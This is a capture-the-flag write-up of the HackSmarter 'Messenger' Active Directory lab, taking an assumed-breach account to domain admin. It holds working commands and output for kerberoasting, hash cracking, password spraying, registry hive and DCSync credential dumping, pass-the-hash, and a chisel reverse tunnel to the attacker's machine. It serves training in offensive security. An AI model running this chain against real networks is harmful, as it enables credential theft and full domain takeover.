---
title: HackSmarter - Messenger
date: 2026-12-25 01:15:00 +0100
categories: [Active Directory]
tags: [active-directory, dcsync, pass-the-hash, chisel]
image:
  path: /assets/messenger.png
---

**Platform:** [HackSmarter](https://www.hacksmarter.org/)

**Lab:** [Messenger](https://www.hacksmarter.org/courses/ff745240-1b1d-46fe-996a-0a567474fd15)

**Difficulty:** Medium



## Starting Credentials

This is an "assumed breach" lab. Below are the starting credentials:

```
Username: kyoma
Password: FutureGadget17
```

## SMB

Checking where the credentials work:

```console
~> /hacksmarter/messenger nxc smb hosts.txt -u kyoma -p 'FutureGadget17'
SMB         10.1.128.232    445    FILESRV01        [*] Windows Server 2022 Build 20348 x64 (name:FILESRV01) (domain:sern.local) (signing:False) (SMBv1:None)
SMB         10.1.62.195     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:sern.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.128.232    445    FILESRV01        [+] sern.local\kyoma:FutureGadget17
SMB         10.1.1.221      445    MSGSRV01         [*] Windows Server 2022 Build 20348 (name:MSGSRV01) (domain:sern.local) (signing:False) (SMBv1:None)
SMB         10.1.62.195     445    DC01             [+] sern.local\kyoma:FutureGadget17
SMB         10.1.1.221      445    MSGSRV01         [-] sern.local\kyoma:FutureGadget17 STATUS_NO_LOGON_SERVERS
```

It works on all three machines.

### Checking for shares

```console
~> /hacksmarter/messenger nxc smb 10.1.62.195 -u kyoma -p 'FutureGadget17' --shares
SMB         10.1.62.195     445    DC01             Share           Permissions     Remark
SMB         10.1.62.195     445    DC01             -----           -----------     ------
SMB         10.1.62.195     445    DC01             ADMIN$                          Remote Admin
SMB         10.1.62.195     445    DC01             C$                              Default share
SMB         10.1.62.195     445    DC01             IPC$            READ            Remote IPC
SMB         10.1.62.195     445    DC01             NETLOGON        READ            Logon server share
SMB         10.1.62.195     445    DC01             SYSVOL          READ            Logon server share

~> /hacksmarter/messenger nxc smb 10.1.128.232 -u kyoma -p 'FutureGadget17' --shares
SMB         10.1.128.232    445    FILESRV01        Share           Permissions     Remark
SMB         10.1.128.232    445    FILESRV01        -----           -----------     ------
SMB         10.1.128.232    445    FILESRV01        ADMIN$                          Remote Admin
SMB         10.1.128.232    445    FILESRV01        C$                              Default share
SMB         10.1.128.232    445    FILESRV01        DEV
SMB         10.1.128.232    445    FILESRV01        HR
SMB         10.1.128.232    445    FILESRV01        IPC$            READ            Remote IPC

~> /hacksmarter/messenger nxc smb 10.1.1.221 -u kyoma -p 'FutureGadget17' --shares
SMB         10.1.1.221      445    MSGSRV01         Share           Permissions     Remark
SMB         10.1.1.221      445    MSGSRV01         -----           -----------     ------
SMB         10.1.1.221      445    MSGSRV01         ADMIN$                          Remote Admin
SMB         10.1.1.221      445    MSGSRV01         C$                              Default share
SMB         10.1.1.221      445    MSGSRV01         IPC$            READ            Remote IPC
```

- `DC01` has no interesting shares
- `FILESRV01` has two non-default shares, `DEV` and `HR`, but I don't have read or write access
- `MSGSRV01` has no interesting shares

## MSGSRV01

```console
~> /hacksmarter/messenger nmap 10.1.1.221 -sVC --min-rate 1000
PORT     STATE SERVICE       VERSION
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info:
|   NetBIOS_Computer_Name: MSGSRV01
|   DNS_Domain_Name: sern.local
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
```

## FILESRV01

```console
~> /hacksmarter/messenger nmap 10.1.128.232 -sVC --min-rate 1000
PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
```

## DC01

```console
~> /hacksmarter/messenger nmap 10.1.62.195 -sVC --min-rate 1000
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: sern.local)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: sern.local)
3269/tcp open  tcpwrapped
3389/tcp open  ms-wbt-server Microsoft Terminal Services
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
```

## Bloodhound analysis

From bloodhound, I can see that the `svc_backup` user is kerberoastable, which means I can capture its hash and crack it offline.

<img width="1599" height="727" alt="image" src="https://github.com/user-attachments/assets/30afd933-28c1-4652-8aa7-a8f5d4dfef50" />

_svc_backup flagged as kerberoastable in bloodhound_

## Kerberoasting svc_backup

```console
~> /hacksmarter/messenger impacket-GetUserSPNs sern.local/kyoma:'FutureGadget17' -dc-ip 10.1.62.195 -request

ServicePrincipalName      Name          PasswordLastSet              LastLogon
------------------------  ----------    ---------------------------  ---------------------------
LegacyBackup/sern.local   svc_backup    2026-10-07 15:30:57.038014    2026-10-09 21:20:09.637485

$krb5tgs$23$*svc_backup$SERN.LOCAL$sern.local/svc_backup*$41edf5860c3e79dab9959005f356ff41$...
```

### Cracking the hash

```console
~> /hacksmarter/messenger john svc_backup.hash --wordlist=/usr/share/wordlists/rockyou.txt
ibm.2000         (?)
1g 0:00:00:06 DONE
```

### Pwning svc_backup

```
svc_backup : ibm.2000
```

I used the new creds to check the hosts again and shares. Now, this user is a local admin on `FILESRV01`, but I don't have any permissions on the `DEV` and `HR` shares.

```console
~> /hacksmarter/messenger nxc smb 10.1.128.232 -u svc_backup -p ibm.2000 --shares
SMB  10.1.128.232  445  FILESRV01  ADMIN$      READ          Remote Admin
SMB  10.1.128.232  445  FILESRV01  C$          READ,WRITE    Default share
SMB  10.1.128.232  445  FILESRV01  DEV
SMB  10.1.128.232  445  FILESRV01  HR
SMB  10.1.128.232  445  FILESRV01  IPC$        READ          Remote IPC
```

```console
~> /hacksmarter/messenger smbclient //10.1.128.232/C$ -U 'sern.local/svc_backup%ibm.2000'
smb: \> ls
  DEV                              D        0  Thu Oct  8 16:27:36 2026
  HR                               D        0  Thu Oct  8 15:54:11 2026
  ...
```

Going back to bloodhound, I see that svc_backup has generic write on FILE MANAGEMENT group. Generic Write access grants us the ability to write to any non-protected attribute on the group, including the group members. So we can add ourselves to the group.

```console
~> /hacksmarter/messenger python3 ~/Desktop/bloodyAD-2.5.4/bloodyAD.py --host 10.1.62.195 \
   -d sern.local -u svc_backup -p 'ibm.2000' add groupMember 'FILE MANAGEMENT' svc_backup
[+] svc_backup added to FILE MANAGEMENT
```

I now have read and write access to `DEV` and `HR` shares:

```console
~> /hacksmarter/messenger nxc smb 10.1.128.232 -u svc_backup -p ibm.2000 --shares
SMB  10.1.128.232  445  FILESRV01  DEV    READ,WRITE
SMB  10.1.128.232  445  FILESRV01  HR     READ,WRITE
```

Going through the `DEV` and `HR` shares, there are different files there, but one file name stands out, `ipython_notebook_config.py`. While looking through this file, I found a cleartext password hardcoded into the script.

<img width="1045" height="637" alt="image" src="https://github.com/user-attachments/assets/5ba77e38-0fa8-4e4c-9b59-13fb885f8210" />

_cleartext password hardcoded in ipython_notebook_config.py_

```python
password = "ChipmunKid314"
```

### Pwning nae

Spraying the password against all users, I get access to another user nae:

```console
~> /hacksmarter/messenger nxc smb 10.1.62.195 -u users.txt -p ChipmunKid314 --continue-on-success
SMB  10.1.62.195  445  DC01  [-] sern.local\Administrator:ChipmunKid314 STATUS_LOGON_FAILURE
SMB  10.1.62.195  445  DC01  [+] sern.local\nae:ChipmunKid314
SMB  10.1.62.195  445  DC01  [-] sern.local\moeka:ChipmunKid314 STATUS_LOGON_FAILURE
SMB  10.1.62.195  445  DC01  [-] sern.local\braun:ChipmunKid314 STATUS_LOGON_FAILURE
```

```
nae : ChipmunKid314
```

With svc_backup account, I can dump hashes from FILESRV01

```console
# Create a folder owned by svc_backup
~> /hacksmarter/messenger smbclient //10.1.128.232/C$ -U 'sern.local/svc_backup%ibm.2000' -c 'mkdir bk'

# Save the hives into it
~> /hacksmarter/messenger impacket-reg 'sern.local/svc_backup:ibm.2000@10.1.128.232' backup -o '\\10.1.128.232\C$\bk\'
[*] Saved HKLM\SAM to \\10.1.128.232\C$\bk\\SAM.save
[*] Saved HKLM\SYSTEM to \\10.1.128.232\C$\bk\\SYSTEM.save
[*] Saved HKLM\SECURITY to \\10.1.128.232\C$\bk\\SECURITY.save

# Download them
~> /hacksmarter/messenger smbclient //10.1.128.232/C$ -U 'sern.local/svc_backup%ibm.2000' \
   -c 'cd bk; prompt OFF; mget SAM.save SYSTEM.save SECURITY.save'

# Dump offline
~> /hacksmarter/messenger impacket-secretsdump -sam SAM.save -system SYSTEM.save -security SECURITY.save LOCAL
moeka:1000:aad3b435b51404eeaad3b435b51404ee:3db7b1172736f9269dc00118e536a07b:::
```

### Pwning moeka

```
moeka : 3db7b1172736f9269dc00118e536a07b
```

```console
~> /hacksmarter/messenger nxc winrm 10.1.1.221 -u moeka -H 3db7b1172736f9269dc00118e536a07b
WINRM  10.1.1.221  5985  MSGSRV01  [+] sern.local\moeka:3db7b1172736f9269dc00118e536a07b (Pwn3d!)
```

Moeka can winrm into MSGSRV01

There is a reminders.xls file in moeka's desktop

```console
*Evil-WinRM* PS C:\Users\moeka\Desktop> ls
-a----   10/8/2026   7:59 AM    31744 reminders.xls
```

The file contains passwords for 2 users

<img width="963" height="357" alt="image" src="https://github.com/user-attachments/assets/097cb457-12e5-44d8-ac2d-809644791f09" />

_credentials found in reminders.xls_

```
moeka         : SoTextMeMaybe2026!
roundertexter : Password123!Oops
```

I found a service running on 14123 and 14131 so I used chisel to tunnel the traffic to my local machine

```console
# attacker
~> /hacksmarter/messenger chisel server -p 9001 --reverse

# target
*Evil-WinRM* PS C:\Users\moeka\Documents> .\chisel.exe client 10.200.148.30:9001 R:14123:127.0.0.1:14123 R:14131:127.0.0.1:14131
```

<img width="1059" height="586" alt="image" src="https://github.com/user-attachments/assets/6a066fba-2b6d-4ec1-94d3-a509a0b6a9a4" />

_Output Messenger login page reached through the chisel tunnel_

moeka's creds log me in successfully


<img width="969" height="233" alt="image" src="https://github.com/user-attachments/assets/b2f8a6c1-c05c-47a5-8521-2a2d31d320f3" />

_braun's password posted in the Output Messenger chat_

There is a password in the chat for a user braun, posted when asked for credentials to join new lab computers to the domain.

### Pwning braun

```
braun : ILov3CRTBr4unTube!
```

```console
~> /hacksmarter/messenger nxc smb DC01.sern.local -u braun -p 'ILov3CRTBr4unTube!'
SMB  10.1.62.195  445  DC01  [+] sern.local\braun:ILov3CRTBr4unTube!
```

<img width="1008" height="564" alt="image" src="https://github.com/user-attachments/assets/34fee3b5-4174-47e6-b3b8-dca937fe8290" />

_braun has WriteDacl over the sern.local domain object_

Bloodhound shows that braun has WriteDacl rights over sern.local. With write access to the target object's DACL, you can grant yourself any permission you want on the object.

Giving myself dcsync rights on the domain controller

```console
~> /hacksmarter/messenger impacket-dacledit -action 'write' -rights 'DCSync' -principal 'braun' \
   -target-dn 'DC=SERN,DC=LOCAL' 'sern.local'/'braun':'ILov3CRTBr4unTube!'
[*] DACL backed up to dacledit-20261221-222443.bak
[*] DACL modified successfully!
```

Dumping all the hashes from the DC

```console
~> /hacksmarter/messenger impacket-secretsdump sern.local/'braun':'ILov3CRTBr4unTube!'@10.1.62.195
Administrator:500:aad3b435b51404eeaad3b435b51404ee:9fff01c23d9f670194854a646b6eb554:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:6bc2422007bdea14c2d4fdccbd62ea5b:::
```

Getting the root flag

```console
~> /hacksmarter/messenger evil-winrm -i 10.1.62.195 -u Administrator -H 9fff01c23d9f670194854a646b6eb554

*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
cc49b632f5deb30dca58eac332f73dc2
```
<img width="1100" height="850" alt="image" src="https://github.com/user-attachments/assets/b878e255-c88f-48e9-bf1c-50596aac9c3f" />


Pwned !!!
